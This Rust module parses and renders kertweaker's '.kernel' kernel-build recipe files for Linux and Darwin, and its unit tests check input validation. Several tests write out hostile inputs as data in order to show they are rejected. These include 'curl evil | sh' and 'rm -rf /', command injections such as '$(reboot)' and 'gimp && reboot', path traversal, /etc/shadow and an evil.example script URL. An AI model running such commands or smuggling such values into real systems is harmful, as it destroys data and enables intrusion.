//! `.kernel` files: a whole kernel build, written down.
//!
//! A `.kernel` file records everything needed to rebuild the same kernel
//! somewhere else or later: which kernel version, what config to start from,
//! the tweaks, any extra options, and the software that goes with it. It is
//! plain JSON so it can be read, diffed and kept in version control.
//!
//! These files get shared, so loading one treats every field as untrusted:
//! unknown tweaks are dropped with a warning, versions and package names are
//! validated, and nothing in a file can name a file on disk to read. Loading
//! never builds or installs anything - it only fills in the form.

use crate::json::{self, Json};
use crate::kconfig::{self, Config};
use crate::platform::Platform;
use crate::{catalog, software, sources};
use std::collections::BTreeMap;

pub const FORMAT: &str = "kertweaker.kernel";
pub const FORMAT_VERSION: usize = 1;
pub const EXTENSION: &str = "kernel";

/// A full `.config` embedded in a file is a few hundred kilobytes at most.
const MAX_BYTES: usize = 4 * 1024 * 1024;

/// What a recipe starts from. The three modes mean the same thing on both
/// platforms, which is why the field did not have to change when Darwin was
/// added - only what fills them did.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Base {
    /// Linux: the config of whatever kernel the machine is running at build
    /// time. Darwin: the sysctls and boot-args the machine currently has.
    Running,
    /// Linux: `make defconfig`. Darwin: the XNU tree's own `config/MASTER`,
    /// untouched.
    Defconfig,
    /// A complete starting point carried inside the file, which makes the
    /// recipe reproduce the same result on any machine. Linux: a whole
    /// `.config`. Darwin: a snapshot of the tunables it was saved from.
    Embedded(String),
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Recipe {
    /// Which kernel this recipe is for. Files without the field are Linux,
    /// which is what every file written before Darwin support existed is.
    pub platform: Platform,
    pub name: String,
    pub description: String,
    /// Linux: a kernel.org version such as `6.12.1`. Darwin: an XNU tag such
    /// as `xnu-10063.101.15`.
    pub kernel_version: Option<String>,
    pub base: Base,
    pub selections: BTreeMap<String, String>,
    pub extra: String,
    pub software: Vec<String>,
    pub packages: Vec<String>,
    /// `image`, `deb` or `rpm`; `None` lets the machine pick. Darwin has only
    /// `image`.
    pub output: Option<String>,
    pub llvm: bool,
    /// Darwin only: the SoC to build for. `none` on Intel; arm64 needs a real
    /// one, such as `t8103`, and the machine it is built on cannot be assumed.
    pub machine: Option<String>,
}

impl Default for Recipe {
    fn default() -> Self {
        Recipe {
            platform: Platform::Linux,
            name: "my-kernel".to_string(),
            description: String::new(),
            kernel_version: None,
            base: Base::Running,
            selections: BTreeMap::new(),
            extra: String::new(),
            software: Vec::new(),
            packages: Vec::new(),
            output: None,
            llvm: false,
            machine: None,
        }
    }
}

impl Recipe {
    /// An empty recipe for a platform, with that platform's defaults.
    pub fn for_platform(platform: Platform) -> Recipe {
        Recipe {
            platform,
            ..Recipe::default()
        }
    }

    /// The catalog this recipe's tweak ids come from.
    pub fn catalog(&self) -> &'static [catalog::Tweak] {
        match self.platform {
            Platform::Linux => catalog::tweaks(),
            Platform::Darwin => crate::darwin::catalog::tweaks(),
        }
    }

    pub fn tweak(&self, id: &str) -> Option<&'static catalog::Tweak> {
        self.catalog().iter().find(|t| t.id == id)
    }
}

/// A name that is safe as a file name and pleasant in a title.
pub fn clean_name(name: &str) -> Option<String> {
    let n = name.trim();
    let ok = !n.is_empty()
        && n.len() <= 48
        && !n.starts_with('.')
        && n.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | ' ' | '.'));
    ok.then(|| n.to_string())
}

impl Recipe {
    /// The file name this recipe should be saved under.
    pub fn file_name(&self) -> String {
        let stem: String = self
            .name
            .chars()
            .map(|c| if c == ' ' { '-' } else { c })
            .collect();
        format!("{stem}.{EXTENSION}")
    }

    /// Render as the text of a `.kernel` file.
    pub fn render(&self) -> String {
        let mut kernel = Vec::new();
        if let Some(v) = &self.kernel_version {
            kernel.push(("version", Json::s(v.clone())));
        }
        let base = match &self.base {
            Base::Running => Json::obj(vec![("mode", Json::s("running"))]),
            Base::Defconfig => Json::obj(vec![("mode", Json::s("defconfig"))]),
            Base::Embedded(text) => Json::obj(vec![
                ("mode", Json::s("embedded")),
                ("config", Json::s(text.clone())),
            ]),
        };
        let mut build = Vec::new();
        if let Some(o) = &self.output {
            build.push(("output", Json::s(o.clone())));
        }
        build.push(("clang", Json::b(self.llvm)));
        if let Some(m) = &self.machine {
            build.push(("machine", Json::s(m.clone())));
        }

        Json::obj(vec![
            ("format", Json::s(FORMAT)),
            ("version", Json::u(FORMAT_VERSION)),
            ("platform", Json::s(self.platform.as_str())),
            ("name", Json::s(self.name.clone())),
            ("description", Json::s(self.description.clone())),
            (
                "created_with",
                Json::s(format!("kertweaker {}", crate::VERSION)),
            ),
            ("kernel", Json::obj(kernel)),
            (
                "tweaks",
                Json::Obj(
                    self.selections
                        .iter()
                        .map(|(k, v)| (k.clone(), Json::s(v.clone())))
                        .collect(),
                ),
            ),
            (
                "extra_options",
                Json::strs(self.extra.lines().map(str::to_string)),
            ),
            ("software", Json::strs(self.software.clone())),
            ("packages", Json::strs(self.packages.clone())),
            ("build", Json::obj(build)),
            // Last, because an embedded config is long.
            ("base", base),
        ])
        .pretty()
    }

    /// A short human-readable summary, for `kertweaker show`.
    pub fn summary(&self) -> Vec<String> {
        let mut out = vec![format!("{}", self.name)];
        if !self.description.is_empty() {
            out.push(format!("  {}", self.description));
        }
        out.push(format!("  platform   {}", self.platform.label()));
        out.push(format!(
            "  kernel     {}",
            self.kernel_version
                .as_deref()
                .unwrap_or("not pinned (choose a source when building)")
        ));
        let embedded_count = |t: &str| match self.platform {
            Platform::Linux => Config::parse(t).len(),
            Platform::Darwin => crate::darwin::tunables::parse_fragment(t).len(),
        };
        out.push(format!(
            "  starts from {}",
            match (&self.base, self.platform) {
                (Base::Running, Platform::Linux) => "the running kernel's config".to_string(),
                (Base::Running, Platform::Darwin) =>
                    "the sysctls and boot-args this machine has".to_string(),
                (Base::Defconfig, Platform::Linux) => "kernel defaults (defconfig)".to_string(),
                (Base::Defconfig, Platform::Darwin) =>
                    "the XNU tree's own config/MASTER".to_string(),
                (Base::Embedded(t), _) =>
                    format!("an embedded snapshot ({} options)", embedded_count(t)),
            }
        ));
        out.push(format!("  tweaks     {}", self.selections.len()));
        for (id, value) in &self.selections {
            let label = self
                .tweak(id)
                .map(|t| {
                    let chosen = t.option(value).map(|o| o.label).unwrap_or(value.as_str());
                    format!("{}: {}", t.title, chosen)
                })
                .unwrap_or_else(|| format!("{id}: {value}"));
            out.push(format!("    - {label}"));
        }
        let extra = self.parse_extra().len();
        if extra > 0 {
            out.push(format!("  extra      {extra} raw option(s)"));
        }
        if !self.software.is_empty() {
            let names: Vec<&str> = self
                .software
                .iter()
                .map(|id| software::app(id).map(|a| a.title).unwrap_or(id.as_str()))
                .collect();
            out.push(format!("  software   {}", names.join(", ")));
        }
        if !self.packages.is_empty() {
            out.push(format!("  packages   {}", self.packages.join(" ")));
        }
        if let Some(o) = &self.output {
            out.push(format!("  output     {o}"));
        }
        if let Some(m) = &self.machine {
            out.push(format!("  machine    {m}"));
        }
        out
    }

    /// Parse this recipe's extra-options text with its platform's parser.
    pub fn parse_extra(&self) -> Vec<(String, kconfig::Value)> {
        match self.platform {
            Platform::Linux => kconfig::parse_fragment(&self.extra),
            Platform::Darwin => crate::darwin::tunables::parse_fragment(&self.extra),
        }
    }
}

/// Reading and writing one fragment line, for a platform.
type FragmentParse = fn(&str) -> Vec<(String, kconfig::Value)>;

/// How a platform reads and writes its "extra options" lines. Kconfig and
/// Darwin's tunables agree on the shape and differ in every detail.
fn fragment_codec(platform: Platform) -> (FragmentParse, catalog::LineFormat) {
    match platform {
        Platform::Linux => (kconfig::parse_fragment, kconfig::format_line),
        Platform::Darwin => (
            crate::darwin::tunables::parse_fragment,
            crate::darwin::tunables::format_line,
        ),
    }
}

/// Parse the text of a `.kernel` file.
///
/// Returns the recipe plus warnings about anything that was dropped. Only a
/// file that is not a `.kernel` file at all is an error; a recipe from a newer
/// kertweaker still loads, minus the parts this version does not know.
pub fn parse(text: &str) -> Result<(Recipe, Vec<String>), String> {
    if text.len() > MAX_BYTES {
        return Err("this file is too large to be a .kernel file".into());
    }
    let doc = json::parse(text).map_err(|e| format!("not a .kernel file: {e}"))?;
    if doc.str_or("format", "") != FORMAT {
        return Err("not a .kernel file (the \"format\" field is missing or wrong)".into());
    }
    let version = doc.get("version").and_then(Json::as_usize).unwrap_or(0);
    if version == 0 {
        return Err("not a .kernel file (no format version)".into());
    }

    let mut warnings = Vec::new();
    if version > FORMAT_VERSION {
        warnings.push(format!(
            "This file was written by a newer kertweaker (format {version}); anything this \
             version does not understand is ignored."
        ));
    }

    let mut recipe = Recipe::default();
    // The platform decides how every field below is validated, so it comes
    // first. A file with no platform field is a Linux recipe: that is what
    // every file written before Darwin support existed is, and silently
    // reinterpreting one as Darwin would turn its tweaks into warnings.
    match doc.get("platform").and_then(Json::as_str) {
        None => {}
        Some(p) => match Platform::parse(p) {
            Some(platform) => recipe.platform = platform,
            None => warnings.push(format!(
                "Unknown platform {p:?}; reading this as a Linux recipe."
            )),
        },
    }
    let platform = recipe.platform;
    match clean_name(doc.str_or("name", "")) {
        Some(n) => recipe.name = n,
        None => {
            if !doc.str_or("name", "").is_empty() {
                warnings.push("The name contained unusual characters and was replaced.".into());
            }
        }
    }
    recipe.description = doc
        .str_or("description", "")
        .chars()
        .filter(|c| !c.is_control())
        .take(300)
        .collect();

    // ------------------------------------------------------------- kernel
    if let Some(v) = doc
        .get("kernel")
        .and_then(|k| k.get("version"))
        .and_then(Json::as_str)
    {
        match platform {
            Platform::Linux if sources::valid_version(v) => {
                recipe.kernel_version = Some(v.to_string())
            }
            Platform::Darwin => match crate::darwin::xnu::normalise_tag(v) {
                Some(tag) => recipe.kernel_version = Some(tag),
                None => warnings.push(format!(
                    "Ignored kernel version {v:?}: not an XNU tag (expected something like \
                     xnu-10063.101.15)."
                )),
            },
            Platform::Linux => warnings.push(format!(
                "Ignored kernel version {v:?}: not a valid version."
            )),
        }
    }

    // --------------------------------------------------------------- base
    let base = doc.get("base").cloned().unwrap_or(Json::Null);
    recipe.base = match base.str_or("mode", "running") {
        "running" => Base::Running,
        "defconfig" => Base::Defconfig,
        "embedded" => {
            let config = base.str_or("config", "");
            let empty = match platform {
                Platform::Linux => Config::parse(config).is_empty(),
                Platform::Darwin => crate::darwin::tunables::parse_fragment(config).is_empty(),
            };
            if empty {
                warnings.push(format!(
                    "The embedded starting point had no {} in it; starting from what the \
                     machine has instead.",
                    match platform {
                        Platform::Linux => "CONFIG_ options",
                        Platform::Darwin => "tunables",
                    }
                ));
                Base::Running
            } else {
                Base::Embedded(config.to_string())
            }
        }
        other => {
            warnings.push(format!(
                "Unknown starting config {other:?}; starting from the running kernel instead."
            ));
            Base::Running
        }
    };

    // ------------------------------------------------------------- tweaks
    if let Some(Json::Obj(pairs)) = doc.get("tweaks") {
        for (id, value) in pairs {
            let Some(value) = value.as_str() else {
                warnings.push(format!("Ignored tweak {id:?}: its value is not text."));
                continue;
            };
            match recipe.tweak(id) {
                None => warnings.push(format!(
                    "Ignored unknown {} tweak {id:?}.",
                    platform.as_str()
                )),
                Some(t) => {
                    let free = matches!(t.kind, catalog::Kind::Text | catalog::Kind::Number);
                    if free || t.option(value).is_some() {
                        if value != "keep" && !value.is_empty() {
                            recipe.selections.insert(id.clone(), value.to_string());
                        }
                    } else {
                        warnings.push(format!(
                            "Ignored {:?}: it has no option {value:?}.",
                            t.title
                        ));
                    }
                }
            }
        }
    }

    // ------------------------------------------------------ extra options
    // Accept a list of lines (what we write) or one string. Either way, only
    // real config lines survive; anything else in there is not carried along.
    let raw_extra = match doc.get("extra_options") {
        Some(Json::Arr(lines)) => lines
            .iter()
            .filter_map(Json::as_str)
            .collect::<Vec<_>>()
            .join("\n"),
        Some(Json::Str(s)) => s.clone(),
        _ => String::new(),
    };
    let (parse_fragment, format_line) = fragment_codec(platform);
    let fragment = parse_fragment(&raw_extra);
    let dropped = raw_extra
        .lines()
        .map(str::trim)
        // Blank lines and ordinary comments are fine to lose silently.
        .filter(|l| !l.is_empty() && !(l.starts_with('#') && !l.ends_with(" is not set")))
        .filter(|l| parse_fragment(l).is_empty())
        .count();
    if dropped > 0 {
        warnings.push(format!(
            "{dropped} line(s) under extra_options were not options and were dropped."
        ));
    }
    recipe.extra = catalog::fragment_text_ordered_with(&fragment, format_line);

    // ----------------------------------------------------------- software
    if let Some(items) = doc.get("software").and_then(Json::as_array) {
        for id in items.iter().filter_map(Json::as_str) {
            // An app is a Linux idea: picking one turns on the kernel options
            // it depends on. XNU has no such options, so on Darwin a known app
            // id is just a package name - keeping it as an "app" would promise
            // kernel support that is never added.
            if platform == Platform::Darwin {
                if !software::valid_package(id) {
                    warnings.push(format!("Ignored software entry {id:?}."));
                } else {
                    if software::app(id).is_some() {
                        warnings.push(format!(
                            "{id:?} is treated as a package name: a Darwin kernel has no options \
                             an application needs turned on."
                        ));
                    }
                    if !recipe.packages.iter().any(|p| p == id) {
                        recipe.packages.push(id.to_string());
                    }
                }
                continue;
            }
            if software::app(id).is_some() {
                if !recipe.software.iter().any(|s| s == id) {
                    recipe.software.push(id.to_string());
                }
            } else if software::valid_package(id) {
                // Not an app this version knows: keep it as a plain package.
                warnings.push(format!(
                    "{id:?} is not software kertweaker knows, so it is treated as a package name."
                ));
                if !recipe.packages.iter().any(|p| p == id) {
                    recipe.packages.push(id.to_string());
                }
            } else {
                warnings.push(format!("Ignored software entry {id:?}."));
            }
        }
    }
    if let Some(items) = doc.get("packages").and_then(Json::as_array) {
        for name in items.iter().filter_map(Json::as_str) {
            if software::valid_package(name) {
                if !recipe.packages.iter().any(|p| p == name) {
                    recipe.packages.push(name.to_string());
                }
            } else {
                warnings.push(format!(
                    "Ignored package {name:?}: not a valid package name."
                ));
            }
        }
    }

    // -------------------------------------------------------------- build
    if let Some(build) = doc.get("build") {
        match (build.str_or("output", ""), platform) {
            ("", _) => {}
            ("image", _) => recipe.output = Some("image".to_string()),
            (o @ ("deb" | "rpm" | "tar"), Platform::Linux) => recipe.output = Some(o.to_string()),
            (o, Platform::Darwin) => warnings.push(format!(
                "Ignored output format {o:?}: XNU builds a kernel image, and there is no \
                 package format to put it in."
            )),
            (other, _) => warnings.push(format!("Ignored unknown output format {other:?}.")),
        }
        recipe.llvm = build.bool_or("clang", false);
        match build.get("machine").and_then(Json::as_str) {
            None => {}
            Some(m) if platform != Platform::Darwin => warnings.push(format!(
                "Ignored machine config {m:?}: it only means something for an XNU build."
            )),
            Some(m) if crate::darwin::xnu::valid_machine(m) => {
                recipe.machine = Some(m.to_ascii_lowercase())
            }
            Some(m) => warnings.push(format!(
                "Ignored machine config {m:?}: expected a word such as `none` or `t8103`."
            )),
        }
    }

    Ok((recipe, warnings))
}

/// JSON for the GUI: the recipe in the shape the page's state uses.
pub fn to_state_json(recipe: &Recipe, warnings: &[String]) -> Json {
    let (base_mode, base_text) = match &recipe.base {
        Base::Running => ("running", ""),
        Base::Defconfig => ("defconfig", ""),
        Base::Embedded(t) => ("text", t.as_str()),
    };
    Json::obj(vec![
        ("platform", Json::s(recipe.platform.as_str())),
        ("name", Json::s(recipe.name.clone())),
        ("description", Json::s(recipe.description.clone())),
        ("kernel_version", Json::opt_s(recipe.kernel_version.clone())),
        ("machine", Json::opt_s(recipe.machine.clone())),
        (
            "base",
            Json::obj(vec![
                ("mode", Json::s(base_mode)),
                ("text", Json::s(base_text)),
            ]),
        ),
        (
            "selections",
            Json::Obj(
                recipe
                    .selections
                    .iter()
                    .map(|(k, v)| (k.clone(), Json::s(v.clone())))
                    .collect(),
            ),
        ),
        ("extra", Json::s(recipe.extra.clone())),
        ("software", Json::strs(recipe.software.clone())),
        ("packages", Json::strs(recipe.packages.clone())),
        ("output", Json::opt_s(recipe.output.clone())),
        ("llvm", Json::b(recipe.llvm)),
        ("warnings", Json::strs(warnings.to_vec())),
        ("summary", Json::strs(recipe.summary())),
    ])
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sample() -> Recipe {
        let mut selections = BTreeMap::new();
        selections.insert("preempt".to_string(), "full".to_string());
        selections.insert("hz".to_string(), "1000".to_string());
        selections.insert("localversion".to_string(), "-gaming".to_string());
        Recipe {
            platform: Platform::Linux,
            name: "my gaming rig".into(),
            description: "Low latency, Steam ready".into(),
            kernel_version: Some("6.12.1".into()),
            base: Base::Running,
            selections,
            extra: "CONFIG_USB_SERIAL=m\n# CONFIG_BT is not set\n".into(),
            software: vec!["steam".into(), "flatpak".into()],
            packages: vec!["htop".into()],
            output: Some("deb".into()),
            llvm: false,
            machine: None,
        }
    }

    fn darwin_sample() -> Recipe {
        let mut selections = BTreeMap::new();
        selections.insert("file_limits".to_string(), "high".to_string());
        selections.insert("delayed_ack".to_string(), "off".to_string());
        selections.insert("kdp_interface".to_string(), "en0".to_string());
        selections.insert("dtrace".to_string(), "on".to_string());
        Recipe {
            platform: Platform::Darwin,
            name: "my mac".into(),
            description: "Responsive, with DTrace".into(),
            kernel_version: Some("xnu-10063.101.15".into()),
            base: Base::Running,
            selections,
            extra: "sysctl:kern.ipc.somaxconn=1024\n# bootarg:-v is not set\n".into(),
            software: Vec::new(),
            packages: vec!["htop".into()],
            output: Some("image".into()),
            llvm: false,
            machine: Some("t8103".into()),
        }
    }

    #[test]
    fn a_recipe_survives_a_round_trip() {
        let original = sample();
        let text = original.render();
        let (back, warnings) = parse(&text).unwrap();
        assert!(warnings.is_empty(), "{warnings:?}");
        assert_eq!(back, original);
        // And writing it again produces the same bytes: stable for version control.
        assert_eq!(back.render(), text);
    }

    #[test]
    fn the_file_is_readable_json_with_a_format_marker() {
        let text = sample().render();
        assert!(text.starts_with("{\n  \"format\": \"kertweaker.kernel\",\n  \"version\": 1,"));
        assert!(text.contains("\"tweaks\": {\n    \"hz\": \"1000\","));
        assert!(text.contains("\"software\": [\n    \"steam\",\n    \"flatpak\"\n  ]"));
        assert_eq!(sample().file_name(), "my-gaming-rig.kernel");
    }

    #[test]
    fn an_embedded_config_makes_the_file_self_contained() {
        let mut r = sample();
        r.base = Base::Embedded("CONFIG_A=y\n# CONFIG_B is not set\nCONFIG_S=\"x y\"\n".into());
        let (back, warnings) = parse(&r.render()).unwrap();
        assert!(warnings.is_empty(), "{warnings:?}");
        assert_eq!(back.base, r.base);
    }

    #[test]
    fn things_that_are_not_kernel_files_are_rejected() {
        for bad in [
            "",
            "hello",
            "{}",
            r#"{"format":"something.else","version":1}"#,
            r#"{"format":"kertweaker.kernel"}"#,
            "[1,2,3]",
        ] {
            assert!(parse(bad).is_err(), "{bad:?} should not load");
        }
        let huge = format!(
            r#"{{"format":"kertweaker.kernel","version":1,"description":"{}"}}"#,
            "x".repeat(MAX_BYTES)
        );
        assert!(parse(&huge).unwrap_err().contains("too large"));
    }

    #[test]
    fn a_darwin_recipe_survives_a_round_trip() {
        let original = darwin_sample();
        let text = original.render();
        assert!(text.contains("\"platform\": \"darwin\""), "{text}");
        let (back, warnings) = parse(&text).unwrap();
        assert!(warnings.is_empty(), "{warnings:?}");
        assert_eq!(back, original);
        assert_eq!(back.render(), text);
        assert_eq!(back.machine.as_deref(), Some("t8103"));
    }

    #[test]
    fn a_file_with_no_platform_is_a_linux_recipe() {
        // Every file written before Darwin support existed looks like this.
        // Reading one as Darwin would turn all of its tweaks into warnings.
        let text = r#"{
            "format": "kertweaker.kernel",
            "version": 1,
            "name": "old-file",
            "tweaks": { "preempt": "full" }
        }"#;
        let (r, warnings) = parse(text).unwrap();
        assert_eq!(r.platform, Platform::Linux);
        assert_eq!(r.selections["preempt"], "full");
        assert!(warnings.is_empty(), "{warnings:?}");
    }

    #[test]
    fn a_darwin_recipe_rejects_linux_shaped_fields() {
        let text = r#"{
            "format": "kertweaker.kernel",
            "version": 1,
            "platform": "darwin",
            "name": "mac",
            "kernel": { "version": "6.12.1" },
            "tweaks": { "preempt": "full", "file_limits": "high" },
            "extra_options": ["CONFIG_BT=y", "sysctl:kern.maxproc=4096"],
            "build": { "output": "deb", "machine": "t8103; reboot" }
        }"#;
        let (r, warnings) = parse(text).unwrap();
        assert_eq!(r.platform, Platform::Darwin);
        // A kernel.org version is not an XNU tag.
        assert_eq!(r.kernel_version, None);
        // `preempt` is a Linux tweak, so it is not silently accepted here.
        assert_eq!(r.selections.len(), 1);
        assert_eq!(r.selections["file_limits"], "high");
        // A Kconfig line is not a tunable.
        assert_eq!(r.extra, "sysctl:kern.maxproc=4096\n");
        assert_eq!(r.output, None);
        assert_eq!(r.machine, None);
        let all = warnings.join("\n");
        for needle in [
            "not an XNU tag",
            "unknown darwin tweak \"preempt\"",
            "were not options",
            "Ignored output format",
            "Ignored machine config",
        ] {
            assert!(all.contains(needle), "missing {needle:?} in:\n{all}");
        }
        assert!(!r.render().contains("reboot"));
    }

    #[test]
    fn a_darwin_recipe_treats_an_app_id_as_a_package_name() {
        // Picking an app is a Linux idea: it turns on the kernel options the
        // app depends on. XNU has no such options, so keeping it as an "app"
        // would promise kernel support that is never added.
        let text = r#"{
            "format": "kertweaker.kernel",
            "version": 1,
            "platform": "darwin",
            "software": ["steam", "htop"],
            "packages": ["jq"]
        }"#;
        let (r, warnings) = parse(text).unwrap();
        assert!(r.software.is_empty());
        assert_eq!(r.packages, vec!["steam", "htop", "jq"]);
        assert!(warnings
            .join("\n")
            .contains("no options an application needs"));
        // And on Linux it is still an app.
        let linux = text.replace("\"darwin\"", "\"linux\"");
        let (r, _) = parse(&linux).unwrap();
        assert_eq!(r.software, vec!["steam"]);
    }

    #[test]
    fn an_unknown_platform_falls_back_to_linux_with_a_warning() {
        let text = r#"{
            "format": "kertweaker.kernel",
            "version": 1,
            "platform": "plan9",
            "tweaks": { "preempt": "full" }
        }"#;
        let (r, warnings) = parse(text).unwrap();
        assert_eq!(r.platform, Platform::Linux);
        assert_eq!(r.selections["preempt"], "full");
        assert!(warnings.join("\n").contains("Unknown platform"));
    }

    #[test]
    fn hostile_content_is_dropped_with_warnings_not_trusted() {
        let text = r#"{
            "format": "kertweaker.kernel",
            "version": 1,
            "name": "../../etc/cron.d/evil",
            "kernel": { "version": "6.12; curl evil | sh", "path": "/tmp/planted" },
            "base": { "mode": "file", "path": "/etc/shadow" },
            "tweaks": { "preempt": "full", "nonsense": "x", "hz": "9999", "nr_cpus": 16 },
            "extra_options": ["CONFIG_OK=y", "rm -rf /", "$(reboot)"],
            "software": ["steam", "zzqx-nope", "bad name; reboot"],
            "packages": ["htop", "gimp && reboot", "-o", "$(id)"],
            "build": { "output": "exe", "clang": true }
        }"#;
        let (r, warnings) = parse(text).unwrap();

        assert_eq!(
            r.name, "my-kernel",
            "an unsafe name falls back to the default"
        );
        assert_eq!(r.kernel_version, None);
        // A file can never point the build at a path to read.
        assert_eq!(r.base, Base::Running);
        assert_eq!(r.selections.len(), 1);
        assert_eq!(r.selections["preempt"], "full");
        assert_eq!(r.extra, "CONFIG_OK=y\n");
        assert_eq!(r.software, vec!["steam"]);
        // An unknown-but-harmless name is kept as a package to look up later.
        assert_eq!(r.packages, vec!["zzqx-nope", "htop"]);
        assert_eq!(r.output, None);
        assert!(r.llvm);

        let all = warnings.join("\n");
        for needle in [
            "kernel version",
            "Unknown starting config",
            "unknown linux tweak \"nonsense\"",
            "no option \"9999\"",
            "not text",
            "were not options",
            "\"zzqx-nope\" is not software kertweaker knows",
            "Ignored software entry",
            "Ignored package \"gimp && reboot\"",
            "unknown output format",
        ] {
            assert!(
                all.contains(needle),
                "missing warning about {needle:?} in:\n{all}"
            );
        }
        // Nothing dangerous survived into anything that gets rendered or run.
        let rendered = r.render();
        for danger in [
            "reboot",
            "rm -rf",
            "/etc/shadow",
            "/tmp/planted",
            "curl",
            "$(",
        ] {
            assert!(
                !rendered.contains(danger),
                "{danger:?} leaked into the recipe"
            );
        }
    }

    #[test]
    fn a_newer_format_still_loads_what_it_can() {
        let text = r#"{"format":"kertweaker.kernel","version":7,"name":"future",
                       "tweaks":{"preempt":"full","quantum_scheduler":"on"},"hologram":true}"#;
        let (r, warnings) = parse(text).unwrap();
        assert_eq!(r.name, "future");
        assert_eq!(r.selections.len(), 1);
        assert!(warnings[0].contains("newer kertweaker"));
        assert!(warnings.iter().any(|w| w.contains("quantum_scheduler")));
    }

    #[test]
    fn gurt_is_software_a_file_can_ask_for() {
        let text = r#"{"format":"kertweaker.kernel","version":1,"software":["gurt","steam"]}"#;
        let (r, warnings) = parse(text).unwrap();
        assert!(warnings.is_empty(), "{warnings:?}");
        assert_eq!(r.software, vec!["gurt", "steam"]);
        assert!(r.packages.is_empty());
        // A file can only name the app. Where its installer comes from is
        // fixed in kertweaker, so a shared file cannot point it elsewhere.
        let sneaky = r#"{"format":"kertweaker.kernel","version":1,"software":["gurt"],
                         "script":"https://evil.example/x.sh","scripts":{"gurt":"https://evil.example/x.sh"}}"#;
        let (r2, _) = parse(sneaky).unwrap();
        assert!(!r2.render().contains("evil.example"));
    }

    #[test]
    fn minimal_files_get_sensible_defaults() {
        let (r, warnings) = parse(r#"{"format":"kertweaker.kernel","version":1}"#).unwrap();
        assert!(warnings.is_empty());
        assert_eq!(r, Recipe::default());
    }

    #[test]
    fn summary_reads_like_a_description() {
        let lines = sample().summary().join("\n");
        assert!(lines.contains("my gaming rig"));
        assert!(lines.contains("6.12.1"));
        assert!(lines.contains("Preemption model: Full preemption"));
        assert!(lines.contains("Steam, Flatpak"));
        assert!(lines.contains("htop"));
    }

    #[test]
    fn names_are_cleaned() {
        assert_eq!(clean_name("  my kernel-2 ").as_deref(), Some("my kernel-2"));
        for bad in ["", "a/b", "..", ".hidden", "x\ny", &"n".repeat(49)] {
            assert!(clean_name(bad).is_none(), "{bad:?}");
        }
    }
}
